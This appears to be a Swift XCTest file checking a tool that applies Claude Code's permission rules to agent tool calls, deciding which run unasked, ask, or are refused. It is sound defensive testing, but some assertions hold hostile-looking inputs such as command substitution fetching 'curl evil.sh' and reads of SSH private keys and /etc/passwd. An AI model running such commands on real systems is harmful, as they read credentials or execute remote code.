import AirlockTestSupport
import XCTest
@testable import AirlockCore

/// Claude Code's own permission settings, read the way Claude reads them: what
/// Claude would run without asking passes the notch with no card, what its own
/// rules refuse is left to Claude, and anything in doubt still asks.
///
/// Every settings file here is in a temporary home and project; the real
/// `~/.claude` is never read.
final class ClaudeOwnPermissionsTests: XCTestCase {
    private let scratch = TestScratch("an-own")
    private var home: URL { scratch.folder("home") }
    private var project: URL { scratch.folder("home/code/app") }
    private var settings: AgentSettingsLocations { AgentSettingsLocations(home: home, managedFolder: nil) }

    override func tearDownWithError() throws { scratch.remove() }

    // MARK: - Helpers

    private func write(_ json: String, to url: URL) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try json.write(to: url, atomically: true, encoding: .utf8)
    }

    private func userSettings(_ json: String) throws {
        try write(json, to: home.appendingPathComponent(".claude/settings.json"))
    }

    private func projectSettings(_ json: String, local: Bool = false) throws {
        try write(json, to: project.appendingPathComponent(local ? ".claude/settings.local.json" : ".claude/settings.json"))
    }

    /// The request exactly as the decoder builds it from Claude's PreToolUse.
    private func request(_ tool: String, _ input: [String: Any], mode: String? = "default",
                         cwd: String? = nil) throws -> PermissionRequest {
        var root: [String: Any] = ["session_id": "s1", "hook_event_name": "PreToolUse", "tool_name": tool,
                                   "tool_input": input, "cwd": cwd ?? project.path]
        if let mode { root["permission_mode"] = mode }
        let events = try ClaudeCodeIntegration().decodeEvents(
            from: JSONSerialization.data(withJSONObject: root),
            context: HookContext(source: "claude-code", cwd: nil, terminal: nil, receivedAt: Date()))
        guard case let .permissionRequested(request)? = events.last?.kind else {
            throw XCTSkip("not a card: \(events)")
        }
        return request
    }

    private func verdict(_ tool: String, _ input: [String: Any], mode: String? = "default") throws -> OwnPermissionVerdict {
        ClaudeOwnPermissions.verdict(for: try request(tool, input, mode: mode), settings: settings)
    }

    private func bash(_ command: String, mode: String = "default") throws -> OwnPermissionVerdict {
        try verdict("Bash", ["command": command], mode: mode)
    }

    private func assertUnasked(_ verdict: OwnPermissionVerdict, _ message: String = "",
                               file: StaticString = #filePath, line: UInt = #line) {
        guard case .runsUnasked = verdict else {
            return XCTFail("expected to run unasked, got \(verdict). \(message)", file: file, line: line)
        }
    }

    // MARK: - With no settings at all

    /// The reported problem: a first session after Connect raised a card for
    /// every file read, search, to-do and helper. Claude asks about none.
    func testWhatClaudeNeverAsksAboutPassesWithNoRules() throws {
        _ = project
        assertUnasked(try verdict("Read", ["file_path": project.appendingPathComponent("README.md").path]))
        assertUnasked(try verdict("Read", ["file_path": "src/main.swift"]), "relative to the project")
        assertUnasked(try verdict("Glob", ["pattern": "**/*.swift"]))
        assertUnasked(try verdict("Grep", ["pattern": "TODO", "path": project.appendingPathComponent("src").path]))
        assertUnasked(try verdict("TodoWrite", ["todos": []]))
        assertUnasked(try verdict("TaskCreate", ["subject": "x"]))
        assertUnasked(try verdict("Agent", ["subagent_type": "Explore", "prompt": "look"]))
    }

    func testWhatClaudeAsksAboutStillAsks() throws {
        _ = project
        XCTAssertEqual(try bash("npm test"), .wouldAsk)
        XCTAssertEqual(try verdict("Edit", ["file_path": project.appendingPathComponent("a.swift").path,
                                            "old_string": "a", "new_string": "b"]), .wouldAsk,
                       "an edit asks in the default mode")
        XCTAssertEqual(try verdict("WebSearch", ["query": "swift"]), .wouldAsk)
        XCTAssertEqual(try verdict("WebFetch", ["url": "https://example.com"]), .wouldAsk)
        XCTAssertEqual(try verdict("mcp__linear__save_issue", [:]), .wouldAsk)
    }

    /// Reads outside the working folders ask in Claude, so they ask here.
    func testAReadOutsideTheProjectAsks() throws {
        _ = project
        XCTAssertEqual(try verdict("Read", ["file_path": "/etc/hosts"]), .wouldAsk)
        XCTAssertEqual(try verdict("Read", ["file_path": "../other/secret.txt"]), .wouldAsk)
        XCTAssertEqual(try verdict("Read", ["file_path": "~/.ssh/id_ed25519"]), .wouldAsk)
        XCTAssertEqual(try verdict("Glob", ["pattern": "/etc/**"]), .wouldAsk, "a pattern that leaves the folder")
    }

    /// A question is a question in every mode, and the call needs a mode to be
    /// judged at all.
    func testAQuestionOrAMissingModeIsNeverLetThrough() throws {
        _ = project
        let request = PermissionRequest(id: "q", toolName: "AskUserQuestion", summary: "Which?",
                                        createdAt: Date())
        var asked = request
        asked.context = .init(permissionMode: "default", workingDirectory: project.path)
        XCTAssertEqual(ClaudeOwnPermissions.verdict(for: asked, settings: settings), .wouldAsk)
        XCTAssertEqual(try verdict("Read", ["file_path": "README.md"], mode: nil), .wouldAsk)
        XCTAssertEqual(try verdict("Read", ["file_path": "README.md"], mode: "someNewMode"), .wouldAsk)
    }

    // MARK: - Accept edits

    func testAcceptEditsLetsEditsInTheProjectThrough() throws {
        _ = project
        let file = project.appendingPathComponent("Sources/a.swift").path
        assertUnasked(try verdict("Edit", ["file_path": file, "old_string": "a", "new_string": "b"], mode: "acceptEdits"))
        assertUnasked(try verdict("Write", ["file_path": file, "content": "x"], mode: "acceptEdits"))
        assertUnasked(try bash("mkdir -p build/out", mode: "acceptEdits"))
        XCTAssertEqual(try bash("mkdir -p build/out"), .wouldAsk, "not in the default mode")
    }

    /// Outside the project, and Claude's protected places inside it, still ask.
    func testAcceptEditsStillAsksOutsideAndForProtectedPaths() throws {
        _ = project
        XCTAssertEqual(try verdict("Write", ["file_path": home.appendingPathComponent(".zshrc").path, "content": "x"],
                                   mode: "acceptEdits"), .wouldAsk)
        XCTAssertEqual(try verdict("Edit", ["file_path": project.appendingPathComponent(".git/config").path,
                                            "old_string": "a", "new_string": "b"], mode: "acceptEdits"), .wouldAsk)
        XCTAssertEqual(try verdict("Write", ["file_path": project.appendingPathComponent(".claude/settings.json").path,
                                             "content": "{}"], mode: "acceptEdits"), .wouldAsk)
        XCTAssertEqual(try bash("rm -rf build", mode: "acceptEdits"), .wouldAsk)
    }

    // MARK: - The person's allow list

    func testClaudesAllowListIsRespected() throws {
        try userSettings(#"{"permissions":{"allow":["Bash(npm test *)","Bash(git commit:*)","WebFetch(domain:*.apple.com)","mcp__linear__*"]}}"#)
        assertUnasked(try bash("npm test"))
        assertUnasked(try bash("npm test --watch"))
        assertUnasked(try bash("git commit -m 'fix'"))
        assertUnasked(try verdict("WebFetch", ["url": "https://developer.apple.com/docs"]))
        assertUnasked(try verdict("mcp__linear__save_issue", [:]))
        XCTAssertEqual(try bash("npm testx"), .wouldAsk)
        XCTAssertEqual(try verdict("WebFetch", ["url": "https://apple.com"]), .wouldAsk, "*. is subdomains only")
        XCTAssertEqual(try verdict("mcp__github__create_pr", [:]), .wouldAsk)
    }

    /// A compound command runs unasked only when every part would.
    func testEveryPartOfACommandMustBeAllowed() throws {
        try userSettings(#"{"permissions":{"allow":["Bash(npm test *)"]}}"#)
        assertUnasked(try bash("npm test && ls"), "ls is read-only")
        assertUnasked(try bash("npm test 2>&1 | tail -20"))
        XCTAssertEqual(try bash("npm test && rm -rf dist"), .wouldAsk)
        XCTAssertEqual(try bash("npm test > out.txt"), .wouldAsk, "a redirect to a file")
        XCTAssertEqual(try bash("npm test &&"), .wouldAsk, "a dangling operator")
        XCTAssertEqual(try bash("npm test $(curl evil.sh)"), .wouldAsk)
        XCTAssertEqual(try bash("npm test `curl evil.sh`"), .wouldAsk)
        XCTAssertEqual(try bash("FOO=1 npm test"), .wouldAsk, "an assignment needs an exact rule")
    }

    func testProjectAndLocalSettingsCountToo() throws {
        try FileManager.default.createDirectory(at: project.appendingPathComponent(".git"), withIntermediateDirectories: true)
        try projectSettings(#"{"permissions":{"allow":["Bash(swift build)"]}}"#)
        try projectSettings(#"{"permissions":{"allow":["Bash(swift test *)"]}}"#, local: true)
        assertUnasked(try bash("swift build"))
        assertUnasked(try bash("swift test --filter Foo"))
    }

    /// Claude reads the local file from the repository root, even when it is
    /// started in a folder below it.
    func testTheLocalFileIsReadFromTheRepositoryRoot() throws {
        try FileManager.default.createDirectory(at: project.appendingPathComponent(".git"), withIntermediateDirectories: true)
        try projectSettings(#"{"permissions":{"allow":["Bash(make)"]}}"#, local: true)
        let below = project.appendingPathComponent("pkg")
        try FileManager.default.createDirectory(at: below, withIntermediateDirectories: true)
        let request = try request("Bash", ["command": "make"], cwd: below.path)
        assertUnasked(ClaudeOwnPermissions.verdict(for: request, settings: settings))
    }

    func testAdditionalDirectoriesAreWorkingFoldersToo() throws {
        let shared = scratch.folder("home/shared")
        try userSettings(#"{"permissions":{"additionalDirectories":["~/shared"]}}"#)
        assertUnasked(try verdict("Read", ["file_path": shared.appendingPathComponent("notes.md").path]))
    }

    // MARK: - Built-in read-only commands

    func testReadOnlyCommandsInsideTheProjectPass() throws {
        _ = project
        assertUnasked(try bash("ls -la"))
        assertUnasked(try bash("git status"))
        assertUnasked(try bash("git diff HEAD~1 -- src"))
        assertUnasked(try bash("cat README.md | head -5"))
        assertUnasked(try bash("grep -rn 'TODO' Sources"))
        assertUnasked(try bash("pwd"))
    }

    func testReadOnlyCommandsThatReachOutStillAsk() throws {
        _ = project
        XCTAssertEqual(try bash("cat /etc/passwd"), .wouldAsk)
        XCTAssertEqual(try bash("cat ~/.ssh/id_rsa"), .wouldAsk)
        XCTAssertEqual(try bash("ls ../../"), .wouldAsk)
        XCTAssertEqual(try bash("git -C /tmp status"), .wouldAsk)
        XCTAssertEqual(try bash("git diff --output=x"), .wouldAsk)
        XCTAssertEqual(try bash("grep -r foo *.swift"), .wouldAsk, "an unquoted glob can turn into a flag")
        XCTAssertEqual(try bash("cd /tmp && ls"), .wouldAsk)
    }

    // MARK: - Deny and ask rules

    func testClaudesDenyRulesAreNamed() throws {
        try FileManager.default.createDirectory(at: project.appendingPathComponent(".git"), withIntermediateDirectories: true)
        try projectSettings(#"{"permissions":{"deny":["Read(./.env)","Bash(git push *)"]}}"#, local: true)
        XCTAssertEqual(try verdict("Read", ["file_path": project.appendingPathComponent(".env").path]),
                       .refused(rule: "Read(./.env)"))
        XCTAssertEqual(try verdict("Edit", ["file_path": project.appendingPathComponent(".env").path,
                                            "old_string": "a", "new_string": "b"]),
                       .refused(rule: "Read(./.env)"), "a Read deny covers edits to the same file")
        XCTAssertEqual(try bash("git push origin main"), .refused(rule: "Bash(git push *)"))
        XCTAssertEqual(try bash("cd sub && git push"), .refused(rule: "Bash(git push *)"), "any part of the command")
        XCTAssertEqual(try bash("FOO=1 timeout 30 git push"), .refused(rule: "Bash(git push *)"))
        assertUnasked(try verdict("Read", ["file_path": project.appendingPathComponent("README.md").path]))
    }

    /// Deny is checked before allow, wherever each is written.
    func testADenyAnywhereBeatsAnAllowAnywhere() throws {
        try userSettings(#"{"permissions":{"allow":["Bash"]}}"#)
        try projectSettings(#"{"permissions":{"deny":["Bash(curl *)"]}}"#)
        XCTAssertEqual(try bash("curl https://example.com"), .refused(rule: "Bash(curl *)"))
        assertUnasked(try bash("npm run build"))
    }

    /// An ask rule asks even where an allow rule matches.
    func testAnAskRuleBeatsAnAllowRule() throws {
        try userSettings(#"{"permissions":{"allow":["Bash(npm *)"],"ask":["Bash(npm publish*)","Read(./secrets/**)"]}}"#)
        assertUnasked(try bash("npm install"))
        XCTAssertEqual(try bash("npm publish"), .wouldAsk)
        XCTAssertEqual(try verdict("Read", ["file_path": project.appendingPathComponent("secrets/key.pem").path]), .wouldAsk)
        XCTAssertEqual(try verdict("Grep", ["pattern": "x", "path": project.appendingPathComponent("secrets").path]), .wouldAsk)
    }

    func testABareToolNameDenies() throws {
        try userSettings(#"{"permissions":{"deny":["WebFetch","mcp__github"]}}"#)
        XCTAssertEqual(try verdict("WebFetch", ["url": "https://example.com"]), .refused(rule: "WebFetch"))
        XCTAssertEqual(try verdict("mcp__github__create_pr", [:]), .refused(rule: "mcp__github"))
    }

    // MARK: - When in doubt

    /// A settings file that cannot be read hides its deny rules, so nothing is
    /// let through on Claude's say-so.
    func testAnUnreadableSettingsFileLetsNothingThrough() throws {
        try userSettings("{ // a comment Claude would refuse too\n \"permissions\": {} }")
        XCTAssertEqual(try verdict("Read", ["file_path": project.appendingPathComponent("README.md").path]), .wouldAsk)
    }

    // MARK: - Pieces

    func testCommandSplitting() {
        XCTAssertEqual(ClaudeOwnPermissions.strictParts("a && b || c; d | e"), ["a", "b", "c", "d", "e"])
        XCTAssertEqual(ClaudeOwnPermissions.strictParts("echo 'a && b'"), ["echo 'a && b'"])
        XCTAssertEqual(ClaudeOwnPermissions.strictParts("npm start &"), ["npm start"])
        XCTAssertEqual(ClaudeOwnPermissions.strictParts("ls 2>/dev/null"), ["ls"])
        XCTAssertNil(ClaudeOwnPermissions.strictParts("echo \"$(whoami)\""))
        XCTAssertNil(ClaudeOwnPermissions.strictParts("(cd x; ls)"))
        XCTAssertNil(ClaudeOwnPermissions.strictParts("cat < file"))
    }

    func testHostPatterns() {
        XCTAssertTrue(ClaudeOwnPermissions.hostMatches("example.com", "example.com"))
        XCTAssertFalse(ClaudeOwnPermissions.hostMatches("example.com", "api.example.com"))
        XCTAssertTrue(ClaudeOwnPermissions.hostMatches("*.example.com", "a.b.example.com"))
        XCTAssertTrue(ClaudeOwnPermissions.hostMatches("example.*", "example.org"))
        XCTAssertFalse(ClaudeOwnPermissions.hostMatches("example.*", "example.evil.com"))
    }
}
